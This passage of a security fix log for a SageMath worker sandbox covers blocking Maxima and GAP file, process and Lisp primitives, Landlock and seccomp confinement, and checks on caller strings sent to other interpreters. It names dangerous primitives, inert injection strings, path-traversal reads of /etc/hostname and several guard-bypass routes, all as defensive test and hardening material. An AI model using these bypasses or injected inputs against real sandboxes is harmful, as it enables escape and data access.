fingerprint; so do `timeit` and a `spherical_plot3d` of a callable.

### Status

Fixed 2026-12-17.

## 127. Maxima and GAP inside the worker could start programs, write files and reach Lisp — critical — DONE

### What was wrong

Sage runs two other interpreters inside the worker process: Maxima, on ECL
(Common Lisp), for calculus, and GAP, through libgap, for groups. Each runs
text. Sage writes most of that text from structured objects, but some of it
carries strings the caller chose (item 125 closed the routes through names and
wrapped values), and an interpreter that reads text does whatever its
language allows. Maxima has `system()`; writes files with `writefile`,
`save`, `stringout`, `with_stdout`, `tex` and the `stringproc` and
`numericalio` packages; loads and runs any file with `load`, `batch` and
`batchload`; starts gnuplot from its plot functions; and reaches raw Lisp
through `?name`, `to_lisp()` and `eval_string_lisp`. GAP has `Exec` and
`Process`, writes files through `PrintTo` and `OutputTextFile` given a file
name, loads kernel modules and can end the process. Nothing of that meets the
validator, the boundary or the process gate (item 121): ECL and GAP start
programs with `fork`/`exec` from C, below Python's audit hooks, and Lisp is
everything.

Found 2026-12-17 while reading the routes for item 125. Verified on real
Sage with inert text: before the fix `parse_string("?foo")` parsed to the Lisp
symbol `foo`, `load(stringproc)` loaded a package that opens files, and
`NameFunction(Exec)` was `Exec`.

### Why critical

Any route that carries caller text into either interpreter, now or found
later, ended in a shell or in Lisp.

### The fix

The worker takes those capabilities out of the interpreters themselves, by
definition rather than by reading text (`src/sagemath_mcp/interpreters.py`).
However the text was written -- built from symbols with `concat`, read with
`parse_string`, or arriving through a route nobody has found -- what it calls
is the refusal.

- Maxima, once Sage imports `maxima_lib` (lazily, through the import hook item
  125 added, so a worker still starts without Maxima): about forty functions
  that start programs, write or read files, reach Lisp, read the worker's
  standard input (its protocol) or end the process are replaced as Lisp
  functions, as their implementations and as special forms, and marked
  translated so that a later Maxima-language definition does not take
  precedence. The parser reads `?name` only from a file in Maxima's own
  installation, which is how its share packages use it. `load` and the
  autoloader take only the packages Sage uses and Maxima's autoloads but
  `numericalio`, `draw`, `visualization` and `tocl`, and inside a vetted load
  only the 67 files those packages load (traced on Maxima 5.49). The file must
  be the one Maxima finds inside its installation, and the loader is handed
  that file. The refusals are put back after every load, so `stringproc`
  (which `parse_string` autoloads) loads without `opena`, `openw` and `openr`,
  and `dynamics` without `plotdf`.
- GAP: the kernel primitives that start a process, write a file, change the
  directory, load a kernel or static module, run the line profiler (which
  opens its file, or `gzip >` in a shell) or end GAP are rebound to a function
  that raises; `IS_LOADABLE_DYN` answers false, so `LoadPackage` skips a
  package that needs a kernel module, as where it is not built. The library functions above them call
  them by name, so printing into a string stream still works: refusing
  `PrintTo` itself crashed GAP, which prints its own errors through it. The
  primitives that read a file or list a directory by name keep working inside
  GAP's root paths, where its library reads its data on first use
  (`SmallGroup`, `TransitiveGroup`), and in Sage's own GAP files (`PSL`'s
  Hurwitz-curve module reads them); nowhere else, and not `*stdin*`, the
  worker's protocol. Those guards keep what they replace in closures, so
  `ContentsLVars`, `ENVI_FUNC` and `BindingsOfClosure` are refused.

The refusals hold no reference to what they replace, so GAP's closure
introspection (`BindingsOfClosure`) and Maxima's property lists have nothing
to hand back.

The automated review of the first version found three gaps, each shown open
on that version with a harmless file and fixed: `load` judged only the base
name, so `load("/tmp/x/nusum.mac")`, or `load(nusum)` after the caller put a
directory first in `file_search_maxima`, ran a planted `nusum.mac`; trust was
a flag set for the whole of a vetted load, so code running inside it (a
caller's function a package calls while loading) parsed `?name` and loaded
`numericalio`; and the one-time part of the program was skipped whole if a
first run was interrupted after its first step. Trust now follows the file
being read and the file being loaded, each wrapper carries its own marker,
and every Lisp variable is prefixed, because Maxima declares `name` special
and a closure over a special variable finds it unbound.

Its second round found four more, each shown open on the reworked version
with inert input and closed: `debugmode: true` switched the Maxima debugger on
by assignment, past the refused function, and the debugger reads the worker's
standard input (now its assignment refuses any value but `false`, and
`describe` and `example`, which prompt, are refused); GAP read any file,
listed any directory and opened `*stdin*` (`StringFile("/etc/hostname")`
returned the host name); GAP's line profiler and `IS_LOADABLE_DYN` were not
refused; and `?"name"`, the third spelling of the Lisp escape, was not
wrapped, although in Maxima 5.49 it reads as a plain string.

Its third round found three more, each checked on the second version with
inert input and fixed: `READ_GAP_ROOT`, which joins its argument to each root
path, read and ran any file through `..`
(`READ_GAP_ROOT("../../../../../../../../etc/hostname")` evaluated the host
name as a GAP variable); refusing `IS_LOADABLE_DYN` and `LOAD_DYN` made
`LoadPackage` fail with an error for a package with a kernel extension, where
GAP skips one whose extension is missing; and `load` searched the live
`file_search_maxima` and `file_search_lisp`, which a caller can set. Now
`READ_GAP_ROOT` takes only a relative name that does not climb out,
`IS_LOADABLE_DYN` answers false rather than raising, GAP's user root (`~/.gap`, which
Sage names whether or not it exists, and which may lie where the worker can
write) is not among the trusted roots, and `load` searches the lists Maxima
started with and accepts only the file of the package asked for. A refusal is
the interpreter's own error, which Sage raises in the caller's call.

Its fourth round found two more: the read guard took any argument that was
not a path inside GAP's roots for one outside, and `READ` also takes an input
stream, so reading a string stream (as `EvalString` does) failed; and loading
kernel modules from GAP's roots let a package's own primitives in (the `io`
package binds `IO_fork`, `IO_execv` and `IO_unlink`), which no list made in
advance can name. A stream is now read as before (a file's was opened through
the guarded `INPUT_TEXT_FILE`, a string's reads nothing), and no kernel module
loads at all: `LOAD_DYN` is refused and `IS_LOADABLE_DYN` answers false.

Its last review before the merge found three more, fixed after it in a
follow-up and checked on real Sage: GAP's library entry
`LoadKernelExtension` loads a package's module without asking
`IS_LOADABLE_DYN`, so a package whose extension is optional failed to load
instead of loading without it (it now answers false too); the guards looked
up `CallFuncList`, `Error` and their other helpers by global name when they
ran, so GAP text that rebound them could keep the primitive a guard handed on
or turn a refusal into nothing (shown with both: the raw primitive was kept,
and `StringFile("/etc/hostname")` read the file); and `READ_GAP_ROOT` went to
the kernel, which searches GAP's user root too (it ran a file planted there).
The helpers are now taken when the program runs, and a root-relative name is
read from the first trusted root that has it. The follow-up's own review
added that a captured operation can still be redirected by a method
(`InstallOtherMethod(PositionSublist, ...)` that finds no `..` let
`StringFile` climb out to `/etc/hostname`): the guards now use only kernel
functions and type filters (`POSITION_SUBSTRING`, `LEN_LIST`,
`APPEND_LIST_INTR`, `IsString`) and call the primitive directly. GAP starts eagerly (0.09 s per worker); Maxima stays lazy.
Runtime only, so corpus verdicts do not move.

### How to verify

`tests/test_interpreters.py` checks the lists and both programs as text and
the installation with stand-ins. On real Sage,
`test_maxima_and_gap_cannot_reach_files_programs_or_lisp` builds the worker's
namespace in a fresh interpreter and checks every refusal by its marker or its
GAP function name, never by calling what was refused: `?foo`, `load(numericalio)`
and `batchload` are refused, a planted `nusum.mac` loads neither by path nor
through an extended search list, code running while a package loads gets
neither `?name` nor `numericalio`, a search list without `###` loads nusum
itself and not numericalio, `debugmode: true` is refused, GAP refuses to read
`/etc/hostname` (directly or through `READ_GAP_ROOT` and `..`), list `/`, open
`*stdin*`, read its user root or load a kernel module, while it reads its
own library and a string stream and answers a kernel-module probe with false,
and `desolve` (with `contrib_ode`),
`desolve_rk4`, `solve_ineq`, an infinite sum, `nusum`, `legendre_p`,
`sposition`, `SmallGroup`, `TransitiveGroup`, a character table, `PGL(2, 7)`
and `PSL(2, 13)`'s Hurwitz-curve module (which reads Sage's GAP files) still
give their answers. The full integration suite passes and the corpus
fingerprint is unchanged.

### GAP's standard streams and its path probes

Two more of GAP's kernel primitives reached past these guards, found while
listing what stayed open before 0.16.0 (2026-12-20). GAP works on a file it
opened by a number, and its standard streams are numbers 0 to 3 (a file it
opens gets 4 or more): in the worker number 0 is its standard input, where
the server's requests arrive, so `READ_LINE_FILE(0)` read the next request,
and 1 to 3 are its standard error (the worker writes its replies through a
descriptor of its own, which GAP has no number for). And `IS_DIR`,
`IsExistingFile`, the other `Is...File` probes, `IsDirectoryPathString` and
`GAP_realpath` answered for any path on the machine (Landlock governs
opening a file, not asking about one). Shown on main: `FD_OF_FILE(1)` gave
1 and `IS_DIR("/etc")`, `IsExistingFile("/etc/hostname")` and
`IsDirectoryPathString("/etc")` gave true.

The ten primitives that work by number (`READ_LINE_FILE`, `READ_BYTE_FILE`,
`READ_ALL_FILE`, `READ_STRING_FILE`, `WRITE_BYTE_FILE`, `CLOSE_FILE`,
`SEEK_POSITION_FILE`, `POSITION_FILE`, `IS_END_OF_FILE`, `FD_OF_FILE`) now
refuse GAP's standard streams and work on its files as before, calling the
primitive directly by its arity (the first version called it through
`CallFuncList`, an operation GAP text can install methods on; Sage 10.10's
GAP calls a function there without consulting them, so a method was never
handed the primitive, but the guard no longer rests on that kernel detail:
review of #380); the six probes answer false outside GAP's
roots and Sage's GAP files, as the read guards already judge a path, and
`GAP_realpath` fail; GAP's library, which probes its own roots, works as
before. The confinement probe checks each stream refused before it is
touched, a library file read by number, a method on `CallFuncList` handed
nothing, and every probe.

The review of #380 found two more primitives that open a name themselves,
where `*stdin*` is id 0: `GAP_CRC` (behind `CrcFile`) returned a checksum of
any readable file, `/etc/hostname` on main, and would have read the request
stream to its end; `DumpWorkspace` opens a saved workspace to print it, and on
an ordinary file made GAP panic, which ends the worker. `GAP_CRC` now takes
the path rule (`CrcFile` of a library file works), as does `READ_NORECOVERY`,
which older GAPs bind; `DumpWorkspace` is refused. A sweep of the kernel's
functions found no other that opens a name: the remaining readers take a
stream, which only `INPUT_TEXT_FILE` (guarded) or a string makes.

### Status

Fixed 2026-12-18; third and fourth reviews of #370 fixed 2026-12-18; its last review fixed in a follow-up 2026-12-18; GAP's standard streams and path probes fixed 2026-12-20; the review of #380 fixed 2026-12-20.

## 128. The worker and the processes it starts could read, write and connect as the user — high — DONE

### What was wrong

Every layer before this one works inside Python or inside an interpreter: the
validator, the boundary, the process gate (item 121), the evaluation gate
(item 126) and the Maxima and GAP refusals (item 127). Sage also starts
interpreters as separate processes it drives with text (gp, Singular and
Maxima through pexpect, which the process gate admits because Sage's own
methods use them), and C code below Python opens files and starts programs
without an audit hook seeing it. Whatever reached one of those ran with
everything the user's account can do: read `~/.ssh` and cloud credentials,
write anywhere the user can, open network connections. Outside the container
nothing else stood in the way.

Found 2026-12-17 while reading the routes for items 125 to 127: pexpect
interpreters are separate processes no in-process refusal reaches, and gp's
`secure` flag can be switched back off by a following line of input.

### Why high

It is the last layer rather than a route: it decides what any remaining or
future route can reach. Without the container, a local install had none.

### The fix

Once the worker has started Sage, it confines itself with Linux's Landlock
(`src/sagemath_mcp/landlock.py`, applied last in `_harden_process`), and
every process it starts inherits the confinement from the kernel:

- it may read and run what is installed (the system directories, Python's and
  Sage's prefixes, `sys.path`, every location `sage.env` resolves, and where
  the programs on `PATH` really are, Nix's, Guix's and Homebrew's stores
  included), but no rule covers the home directory itself or a directory
  holding it;
- it may read the system's configuration, `/proc` and `/sys` (Landlock also
  keeps it from reading another process's `/proc` entries, such as the
  server's environment), and nothing else in the home directory;
- it has a directory of its own, which the server makes and removes, holding
  its home (`HOME`, `DOT_SAGE` and every variable `sage-env` derives from it)
  and its temporary directory, and may write only there and in an
  `MPLCONFIGDIR` an operator set, never in a directory holding code or inside
  one, and run nothing it wrote;
- it may open no TCP connection and bind no TCP port (Landlock ABI 4), create
  no UNIX socket (a seccomp filter), and send no signal to and reach no
  abstract socket of a process outside it (ABI 6); every thread is confined
  where the kernel can (ABI 8).

Landlock needs Linux 5.13 or later, and a container that lets its system
calls through (Docker's and containerd's default seccomp profiles do).
Where it is unavailable the worker runs as before and says so once on
standard error, which the server logs, and `check_sage_health` reports
`confinement` as `none: <why>` rather than `landlock (ABI n)`.
`SAGEMATH_MCP_SECURITY_REQUIRE_LANDLOCK=1` makes a missing Landlock refuse
every call instead; the published container images set it. Confining takes
2 ms.

### How to verify

`tests/test_landlock.py` checks the system calls against a stand-in libc
(the packed structures, the rights per ABI) and the rules against a stand-in
kernel, without ever confining the test process. On real Sage,
`test_a_confined_worker_reads_and_writes_only_what_sage_needs` confines a
fresh interpreter after building the worker's namespace: it still
integrates, builds a group, factors, plots and drives gp, and it cannot read a
file in the home directory, write there or open a TCP connection; and
`test_the_health_probe_reports_the_workers_landlock` reads the confinement
back through `check_sage_health`. The whole integration suite runs with every
worker confined.

### Review of #371

CI's fresh container, then the review, found the first rules wrong in five
ways, each fixed test-first and verified on real Sage (2026-12-18):

- **A fresh home broke the worker.** CI's container had no `~/.sage` or
  `~/.sympow` yet. A worker that first imports Sage after confining (a
  pure-Python worker: its call bookkeeping imports Sage's expression type)
  died in `os.makedirs(DOT_SAGE)`, and sympow failed to create its cache
  folder: 50 integration tests failed.
- **The writable home directories held code that runs unconfined.**
  `sage-env` sources `DOT_SAGE/sagerc` as shell code, Sage unpickles its
  lazy-import cache from `DOT_SAGE/cache` and puts `DOT_SAGE/local`
  (`PYTHONUSERBASE`) on `sys.path`, Maxima loads the compiled packages in its
  userdir (`DOT_SAGE/maxima/binary/.../*.fas`), and `~/.cache` holds pip's and
  uv's caches, uvx's install of this server among them. A worker that may
  write there can plant code for the next worker before it confines itself,
  for the next server start, or for the user's own Sage. With the first rules
  a confined process wrote into `~/.sage` and `~/.cache`. Now the worker gets
  a fresh home before it imports Sage (`_private_home`): `HOME`, `DOT_SAGE`
  and every variable derived from it point into a private directory, the
  real home is only read, and Maxima's compiled packages are copied over from
  where the worker cannot write, because one of them takes 2.7 s to compile.
  Independently, no write rule may now reach a directory holding code, lie
  inside one or be one.
- **The directory the server started in was readable.** `python -m` puts it
  first on `sys.path`, whose entries the rules open: a server started from the
  home directory gave its worker read access to all of it (the first rules,
  with the home on `sys.path`, read a file planted there). The worker now
  starts with `PYTHONSAFEPATH=1`, and no rule covers the home directory or a
  directory holding it (`/`).
- **Programs and data outside the fixed prefixes were unreachable.** On Nix,
  Guix and Homebrew on Linux the programs on `PATH` resolve into stores of
  their own, which Landlock judges, and an operator can move Sage's data
  directories (`GRAPHS_DATA_DIR`, `CREMONA_LARGE_DATA_DIR`, ...) anywhere. The
  rules now read the real location of every `PATH` entry outside the home
  directory and the three stores, and every location `sage.env` resolves.
  The passagemath CI lane then showed why that list must be the
  configuration names only: passagemath's `sage.env` keeps `HOME` in a module
  variable, `home_dir`, which was now the private home, so it was taken for
  part of the installation and the rule against writing where code is
  dropped the write rules on the home and on `/tmp`. Only upper-case names
  count, and nothing inside the worker's own directories does.
- **The images' required Landlock failed silently.** On a host without
  Landlock every call was refused with no word before. The server now logs
  at startup that Landlock is required and missing, and how to run without
  it; `/ready` already answered 503 with the same reason.

Its second round found six more, each fixed and checked on real Sage
(2026-12-18):

- **Workers could write into each other's homes.** Every home lay in the
  temporary directory, which every worker could write, so one worker could
  plant code in another's (its lazy-import cache is unpickled before it
  confines itself) or tamper with another client's session; with the first
  rules a confined process wrote into `/tmp`. Now the server makes a
  directory per worker (`SAGEMATH_MCP_WORKER_DIR`) holding its home and its
  temporary directory (`TMPDIR`), and a worker may write only its own: no
  rule covers the temporary directory as a whole.
- **Killed workers left their homes behind.** A worker killed on a timeout
  or a cancel never ran its cleanup; the server now removes the directory
  whenever it reaps or replaces a worker.
- **Pathname UNIX sockets were reachable.** Landlock does not cover
  connecting to one, and the user's session bus is one: through it
  `systemd-run --user` runs anything, unconfined. The worker now installs a
  seccomp filter, on every thread, that refuses `socket(AF_UNIX, ...)` and
  every system call of another architecture (connected pairs, which
  multiprocessing uses, stay offered), and it no longer passes on
  `XDG_RUNTIME_DIR`; with the first rules a confined process created one.
- **Threads started before confinement stayed outside it.** Sage's import
  starts threads (OpenBLAS's), and `landlock_restrict_self` confines only the
  calling thread unless told otherwise: the worker now confines every thread
  where the kernel can (ABI 8), and `check_sage_health` says how many stayed
  outside where it cannot.
- **Startup code could no longer name `~`.** `HOME` now moves into the
  worker's directory only after the startup code has run.
- **A `sage.env` path list was one path.** `SAGE_DATA_PATH` is split.

The images build Maxima's compiled package once, inside Sage's prefix, where
workers copy it from (compose and the chart mount a tmpfs over `~/.sage`).

`test_a_confined_worker_keeps_to_a_home_of_its_own` runs a pure-Python and a
Sage worker with a new, empty home (outside the temporary directory) and
checks that they integrate, solve an ODE through Maxima, plot and run sympow
while nothing appears in that home; the Landlock probe now puts the home
directory on `sys.path`, tries to plant files in `~/.sage` and `~/.cache` and
in the temporary directory outside its own, and opens a UNIX socket (refused)
and a connected pair (offered); `test_startup_code_still_reads_the_real_home`
reads a file in the home directory from the startup code, and
`test_each_worker_has_a_directory_the_server_removes` follows a worker's
directory through a cancel, a crash and a shutdown.

Its last review before the merge noted that on kernels below ABI 4 (TCP)
and ABI 6 (signals and abstract sockets) `check_sage_health` reported the
confinement as whole; it now names what the kernel could not confine.
Unit tests cover the private home, the filters, the store and `sage.env`
locations, `PYTHONSAFEPATH` and the startup message.

### Follow-up: shared memory, `/dev` and `/proc`

The inventory of known issues before 0.16.0 found three rules wider than the
worker needs. `/dev/shm` was writable, and so listable, by every worker:
it holds the POSIX shared memory and semaphores of every process of the
user (a browser's on a desktop, the other workers' in a container), so a
worker could list them and make directories, links, sockets and FIFOs there.
All of `/dev` was readable, every device node the user may open. And all of
`/proc` was: Landlock keeps a confined process from another's environment
and memory, which need ptrace access, but not from its command line. Shown
on main with a confined interpreter: it listed `/dev/shm` and read
`/proc/1/cmdline`.

Now `/dev/shm` takes only what a semaphore needs (glibc makes one under a
temporary name, links it into place and unlinks it: reading, writing,
making, removing and truncating a file), not listing; Singular's
`resources.lib`, which its interface loads at start, and multiprocessing's
locks take semaphores, and Singular's interface failed to start without
them. Landlock judges a directory, not the files in it, so that is the
narrowest rule that keeps Singular. `/dev` is the device nodes the worker
uses (`null`, `zero`, `urandom`, the terminals, ...), and `/proc` the
worker's own entry and the system-wide files programs read (`cpuinfo`,
`meminfo`, `mounts`, `sys`, ...).

The Landlock probe now checks that listing `/dev/shm` and making a directory
there are refused while a multiprocessing lock is taken, that another
process's command line is refused, and that the worker's own `/proc` entry and
`/proc/cpuinfo` are read; a unit test pins the rules. Singular's interface, gp,
Maxima, plotting and `@parallel` work as before.

Its review found the narrower `/proc` rules could be lost: a Landlock rule
is tied to an inode, and procfs makes a fresh inode each time it looks an
entry up again, once the kernel has reclaimed its dentry (memory pressure,
`drop_caches`); the rule on `/proc`, the mount's root, never was. The worker
now keeps the descriptor of each rule on a procfs entry open for its life,
which keeps the dentry, and what lies below `/proc/self` is looked up under
it. Not shown on real Sage: reclaiming dentries on demand flushes the
host's caches. A process the worker starts reads no `/proc` entry of its
own: its entry appears after the rules are made, and only the worker's is
named. gp, Singular, Maxima and `@parallel`'s forked children need none (the
integration suite runs them all confined).

### Status

Fixed 2026-12-18; two reviews of #371 fixed 2026-12-18; its last review's note followed up 2026-12-18; shared memory, `/dev` and `/proc` narrowed 2026-12-20; its review fixed 2026-12-20.

## 129. Sage pasted caller strings into the source it sends Maxima, GAP, PARI, Singular and gp — critical — DONE

### What was wrong

Some Sage functions paste an argument into the text they send another
interpreter, or hand a string argument to it as it is. `desolve` evaluated a
string initial condition or variable as Maxima (`P(ics[2])`, `P(ivar)`), and
`desolve_rk4`, `desolve_laplace`, `reduce_trig`, `factor(dontfactor=...)`,
`expand_trig` and `taylor` formatted `str()` of their arguments into Maxima
commands. `PermutationGroup(gap_group=...)` (and `PGL(n, q)` and the other named
groups built on it), `UniversalCyclotomicField()(...)`,
`number_of_tuples(..., algorithm='gap')` and `semidirect_product(...,
check=False)` handed text to `libgap.eval`. `simon_two_descent` formatted its
limits into PARI, `groebner_basis('singular:std', **options)` wrote option
names into a Singular process, and a Dokchitser L-series (from
`symsquare_lseries()`) handed its strings, including a whole gp program
(`pari_precode`), to a gp process. The interpreter then ran whatever the
string said.

Found 2026-12-17 in the sweep for items 125 and 126. Verified on real Sage
with inert strings: on main, `desolve(..., ics=[0, 1, '0;b'])`,
`expand_trig(full='true;b')`, `taylor('x;b', 0, 3)`,
`simon_two_descent(lim1='1;b')` and Dokchitser's `init_coeffs(...,
pari_precode='1')` and `set_coeff_growth('2;b')` ran in their interpreters, and
the GAP, Singular and remaining Maxima cases reached the interpreter's parser
and failed there.

### Why critical

Each is source text in an interpreter, and gp and Singular run as their own
processes, outside every in-process refusal (item 127).

### The fix

Each such argument must read as what the parameter is for: a number, a name,
an expression, a GAP group constructor, a list of permutations or numbers
(`src/sagemath_mcp/arguments.py`). The check is on the text the interpreter
would get, `str()` of the value, so Sage numbers and symbols pass, and a `;`, a
quote, a call that is not mathematics, or a name that reaches files or
programs (`system`, `extern`, `Exec`, `load`, ...) does not. Where Sage itself
passes such strings, the check sits where only caller code arrives: the
`desolve` family and the tuple counters are guarded in the namespace, and the
Dokchitser and `Expression` methods at the boundary, when caller code reads
them (Sage's modular forms give an L-series a gp program of their own).
Elsewhere the method itself is guarded with a grammar that admits what Sage
sends: `PermutationGroup_generic.__init__` (Sage's named groups build
`'PGL(2,7)'`, `'AtlasGroup("Suz")'`), `semidirect_product`,
`UniversalCyclotomicField._element_constructor_`, `simon_two_descent` (whole
numbers), `_groebner_basis_singular_raw` (identifier option names) and
Dokchitser's numeric methods. A refusal is a `SecurityViolation` naming the
argument and what it must read as.

### How to verify

`tests/test_arguments.py` checks every grammar against what Sage and
mathematics write and against injected text, and every guard with stand-ins.
On real Sage, `test_caller_strings_reach_no_interpreter_as_source` refuses each
route with an inert string, and the counterweight
`test_arguments_written_as_source_still_work` solves the same equations with
numbers, builds `PermutationGroup(gap_group='SymmetricGroup(3)')`, `PGL(2, 7)`
and `MathieuGroup(11)`, counts tuples through GAP, reads a cyclotomic number,
runs Singular's Groebner basis with `redSB=True`, factors, expands, reduces,
takes a Taylor series, evaluates two L-series and runs Simon's descent. The
full integration suite passes and the corpus fingerprint is unchanged.

### Review of #372

The automated review found eight more gaps, each checked on real Sage or
against the source and fixed (2026-12-18):

- **A tool's prelude unguarded the namespace.** Every tool runs
  `from sage.all import *` in the session, which put Sage's own `desolve`,
  `desolve_rk4` and the tuple counters back in place of the guards. The
  guards are now also installed in `sage.all` (whose names the prelude
  imports and `sage_eval` evaluates against), and the reseal after every tool
  call guards the namespace again.
- **Sage's own spelling of inverse functions was refused.** `str(arctan(2))`
  is `arctan(2)`, so `desolve(..., ics=[0, arctan(2)])` failed; the number
  grammar now admits the `arc...` names, the reciprocal hyperbolic functions
  and `arctan2(y, x)`.
- **The functions that call a guarded method went around the boundary.**
  `taylor(f, ...)` and `factor(f, dontfactor=...)` call the `Expression`
  methods inside Sage; they are guarded in the namespace too, and a vetted
  star import that exports `factor` (`sage.modular.dims`, `sage.rings.qqbar`)
  no longer rebinds it to the module's unguarded object (the same function,
  which a test asserts).
- **Sage's aliases were not guarded.** `trig_expand` and `trig_reduce` are
  `expand_trig` and `reduce_trig` under other names, and the rules were
  looked up by the name read; a test now asserts every name bound to a
  guarded method is guarded.
- **A tuple went past the L-series check.** `init_coeffs` unpacks a tuple `v`
  with no `w` into all six arguments, `pari_precode` included; the check
  unpacks it the same way, once.
- **An unchecked semidirect product handed GAP the caller's images.** With
  `check=False`, Sage hands GAP each automorphism's images; they must now be
  Sage's own permutations.
- **Maxima's text could still name its file functions.** Strings that reach
  Maxima through `taylor` and `nintegral` must now read as numbers or names
  (an allowlist of calls), and the names refused anywhere now include
  Maxima's file functions and string builders and gp's PostScript writers.
  Dokchitser's coefficient strings keep the expression grammar, because they
  are PARI expressions in `k`.
- **A method read through a lazy-import proxy was not guarded.** The
  boundary now guards it as it guards one read off the class itself.

Its second round found three more, fixed and checked on real Sage
(2026-12-18): the permutation grammar refused `(1,2)(3,4)`, Sage's own text
for disjoint cycles (with no names allowed, nothing can be called, so the
check against calling a value no longer applies there); the checks read an
object's text once and Sage read it again, so an object of a class caller
code defined could pass with one text and reach the interpreter with another
(now its values are refused before their text is read, and
`simon_two_descent` takes Sage's `Integer` by class, not by name); and a
Dokchitser L-series' private methods (`_gp_eval`, `_gp_call_inst`,
`_gp_set_inst`) send text to gp as it is, and `cost`/`num_coeffs` paste their
argument into gp's (the private ones are withheld, the two guarded).

Its last review before the merge found three more routes into a Dokchitser
L-series' gp, each shown reaching gp on the merged version and refused after
the follow-up: `init_coeffs`' last two arguments (`MaxImaginaryPart = %s`,
`MaxAsympCoeffs = %s`), also inside the tuple it unpacks and when Sage
forwards them from a Hecke triangle form's `lseries`, now checked on the
class on every route; the parameters `gp()` writes into a new gp
(`conductor = %s` and five more), which caller code can assign before a
`copy` starts one, now checked where gp is given them; and a symbolic value
in a numeric argument (`check_functional_equation(function('f')(2))` sent
`checkfeq(f(2))`), now judged like a string, as is each coefficient of a
list. Its own review found that this judged the point too, which Sage turns
into a complex number before gp sees it, refusing `L(zeta(3))` and
`L(AA(2).sqrt())`: now only the arguments Sage writes as they are (`c`, `k`,
`T`) are judged whatever their type; and that a keyword beside the tuple
`init_coeffs` unpacks hid the tuple's own limit, which Sage writes over it.

### Status

Fixed 2026-12-18; two reviews of #372 fixed 2026-12-18; its last review fixed in a follow-up 2026-12-18.

## 130. A subclass, `super()` and a stored private attribute went around the L-series and `Expression` guards — critical — DONE

### What was wrong

Item 129 guards the methods that write their arguments into another
interpreter's source where caller code reads them, by the class of the object
read. Four routes went around that:

- **`super()`.** A read through `super(E, e)` was judged by the class of the
  proxy, `super`, so `super(E, e).factor` was Sage's own `Expression.factor`,
  past the `dontfactor` check, and inside a class derived from Dokchitser's,
  `super()._gp_eval` was the method that runs its argument as a gp program.
- **A class derived from Dokchitser's.** Its methods and properties are the
  caller's: a property read once by the check on the parameters `gp()` writes
  could answer differently when `gp()` read it again.
- **A stored private attribute.** Caller code could not read an L-series'
  private attributes, but it could write them: `copy(L)` rebuilds the series
  from its `__dict__` and replays the arguments `init_coeffs` stored in
  `_Dokchitser__init`, `pari_precode` (a gp program) among them. The same
  value merged in by `sage_wraps(o)(L)`, which copies `o.__dict__` onto `L`,
  went past a refusal of the store.
- **Text chosen by a list's class, and a bare name.** The checks judged each
  item of a list, but Sage writes `str()` of the list itself (`desolve_rk4`'s
  initial conditions, the `gammaV` a copy writes into gp), and a list of a
  class caller code derived prints what its `__repr__` says. And a string
  argument that read as an identifier was not judged at all, so
  `check_functional_equation('quit')` handed gp a bare `quit`, which gp calls
  with no parentheses.

Found 2026-12-19: the stored attribute, the list and the bare name by the
review of #373, the `super()` and subclass routes while fixing them. Verified
on real Sage with inert arguments: on main, each case below reached its
interpreter (`super()._gp_eval('1')` returned gp's `1`, gp printed its
defaults for `'default'`, Maxima parsed `x;b`, and `copy(L)` replayed a stored
`pari_precode` of `1`).

### Why critical

`super()._gp_eval` and a replayed `pari_precode` run caller text as a gp
program in a gp process, where no in-process refusal applies (item 127) and,
without Landlock (item 128), nothing confines it.

### The fix

- A read through `super()` is judged as a read off the object the proxy is
  bound to, or its class (`arguments.behind_super`), at the boundary and in
  `guard_method`: the method rules, the private-attribute refusal, the
  symbolic ring's `symbol` check and the `format` field check all apply.
- `gp()` refuses an L-series of a class caller code derived; every gp call an
  L-series makes goes through it.
- A private attribute of a class whose private attributes are withheld is
  refused when stored or deleted, not only read (`boundary.reach`, which every
  store passes), and `update_wrapper`, which every copy of attributes by name
  goes through, refuses such an object on either side.
- A list or tuple of a class caller code derived is refused before its items
  are read, wherever the checks flatten one; and every string argument of the
  L-series' numeric methods is judged, a name included (a name the grammar
  admits passes, so `taylor_series(var='w')` still works).

### How to verify

`tests/test_arguments.py`, `tests/test_boundary.py` and
`tests/test_sage_worker.py` check each refusal with stand-ins. On real Sage,
`test_caller_strings_reach_no_interpreter_as_source` refuses all eight routes
with inert arguments, each shown reaching its interpreter before the fix, and
`test_arguments_written_as_source_still_work` still factors through `super()`,
decorates a function with `sage_wraps`, copies and evaluates L-series and
names a Taylor series' variable.

### Review of #374

Its review found three more ways around these refusals, all present before
it, each shown reaching its interpreter on the merged version with inert
arguments and refused after (2026-12-19):

- **A tuple read two ways.** The checks read the tuple `init_coeffs` unpacks
  by index, Sage by iterating, so a tuple of a class caller code derived
  could show the check an empty `pari_precode` and give Sage a gp program. It
  is refused before either reads it, on the boundary route and on the class.
- **`copy` set attributes outside every store.** `copy` and `deepcopy` apply
  what `__reduce__` returns as state to whatever its callable built
  (`y.__dict__.update(state)`), and caller code writes its own class's
  `__reduce__`: a copy built a Dokchitser L-series with a stored gp program,
  or wrote a name into a module's globals. `update_wrapper` was not the only
  copier of attributes after all. The worker's `copy` now applies state only
  to an object of the copied object's own class.
- **A class was known by the module it named.** `__module__` is a string, and
  three-argument `type()` takes it from a dict, so a list class naming
  `sage.structure.sequence`, or an L-series class naming Dokchitser's module,
  passed for one of Sage's. A class is now Python's or Sage's own only if
  every class in its MRO, and in its metaclass's, is the object its module
  binds under its qualified name. Caller code could also set names on the
  modules it reaches (`codes.decoders`), where a module's functions read their
  globals and that identity check looks; setting or deleting an attribute of
  a module is now refused.

That follow-up's own review (#375) found that the identity check refused
Sage's own numbers whose classes Sage builds at run time (a polynomial
quotient ring's element is a `..._with_category.element_class`, through
`Fields.element_class` and the other category classes, none bound by a
module), and that a forged class could still be bound inside one of Sage's
classes, which the check follows a qualified name through
(`Sequence_generic.P = P`). Classes Sage's `dynamic_class` builds are now
recorded as they are made: those that existed before caller code ran, and
each one `dynamic_class_internal` itself makes from a class of methods that
is Sage's own, known by the code object of the frame that makes it; a class
caller code makes with the same metaclass is not. And no attribute is set
on, or deleted from, one of Python's or Sage's classes, nor copied onto one
by `update_wrapper`. Both shown on that version with inert arguments, the
quotient ring's element refused and the bound class accepted, and the
reverse after. Its review of that found the same forgeable pair in
`simon_two_descent`'s whole-number check, which took a class named
`("sage.rings.integer", "Integer")` for Sage's `Integer`: it now compares the
class itself.

### Status

Fixed 2026-12-19; its review fixed in a follow-up 2026-12-19, and that
follow-up's review before its merge.

## 131. Caller code could rewrite what one of Sage's own objects writes into another interpreter — critical — DONE

### What was wrong

Items 129 and 130 judge an argument's text and refuse one of a class caller
